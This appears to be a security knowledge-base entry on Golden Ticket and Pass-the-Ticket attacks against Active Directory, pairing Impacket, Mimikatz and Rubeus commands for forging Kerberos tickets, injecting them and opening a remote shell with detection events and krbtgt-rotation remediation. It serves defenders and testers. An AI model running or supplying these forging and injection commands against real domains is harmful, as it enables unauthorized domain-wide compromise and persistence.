---
id: AD-GOLDEN-TICKET-PTT
title: "Golden Ticket & Pass-the-Ticket"
category: active-directory
attack: ["T1558.001", "T1550.003"]
platforms: ["windows", "linux", "ad"]
tags: ["kerberos", "golden-ticket", "pass-the-ticket", "persistence"]
tools: ["mimikatz", "impacket", "rubeus"]
risk: high
---
# Golden Ticket & Pass-the-Ticket

> **ATT&CK:** T1558.001, T1550.003 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** high

## Overview

Pass-the-Ticket (PtT) reuses stolen Kerberos tickets (TGT or service tickets) to authenticate without the plaintext password. A Golden Ticket is a self-forged TGT: with the krbtgt account's NT hash (or AES key) and the domain SID, an attacker mints a TGT for any user — including a fake or disabled one — as any group, granting domain-wide access and long-term persistence that survives the victim user's password reset. It is used post-DCSync for persistence and privilege escalation.

## Commands

```bash
# Impacket: forge a Golden Ticket as administrator -> administrator.ccache.
ticketer.py -nthash <KRBTGT_NTHASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> administrator
# Forge using the krbtgt AES256 key (blends in where AES is the norm).
ticketer.py -aesKey <KRBTGT_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> administrator
# Pass-the-ticket on Linux: use the forged ccache to get a shell.
export KRB5CCNAME=administrator.ccache ; psexec.py -k -no-pass <DOMAIN>/administrator@<TARGET_FQDN>
# Mimikatz: forge and inject a Golden Ticket into the current session.
kerberos::golden /user:administrator /domain:<DOMAIN> /sid:<DOMAIN_SID> /krbtgt:<KRBTGT_NTHASH> /ptt
# Inject a stolen or forged ticket into the current logon session.
Rubeus.exe ptt /ticket:<TICKET.kirbi>
# Request a legitimate TGT to a ccache, then pass it to Kerberos-aware tools.
getTGT.py <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP> ; export KRB5CCNAME=<USER>.ccache
```

## Detection & OPSEC

Forged TGTs often have anomalies — ticket lifetimes longer than the domain policy (Mimikatz defaults to 10 years), accounts that do not exist or are disabled, or RC4 encryption where the domain uses AES. A hallmark detection is a TGS request (event 4769) that has NO preceding AS request (event 4768) for the same account from that host, because a Golden Ticket skips the AS exchange with the DC. Pass-the-ticket shows 4624 Type 3 logons and 4768/4769 patterns inconsistent with the source host's normal behavior. Defender for Identity flags 'Suspected Golden Ticket usage' (encryption downgrade, nonexistent account, ticket anomaly, time anomaly). Silver tickets (service-specific, T1558.002) avoid the DC entirely and are even stealthier.

## Remediation

Protect the krbtgt hash above all — treat any DCSync/NTDS exposure as full domain compromise and rotate the krbtgt password twice (waiting the replication/max-ticket-lifetime interval between resets) to invalidate existing Golden Tickets. Enforce AES Kerberos encryption and short, policy-compliant TGT lifetimes so long-lived RC4 tickets stand out. Add privileged accounts to the Protected Users group (no RC4, no delegation, short ticket life). Monitor for 4769 without a matching 4768, tickets referencing nonexistent/disabled accounts, and abnormal ticket lifetimes; deploy Defender for Identity. Apply least privilege and the tiered admin model so reaching krbtgt requires compromising Tier 0.

## References

- https://attack.mitre.org/techniques/T1558/001/
- https://attack.mitre.org/techniques/T1550/003/
- https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets/golden

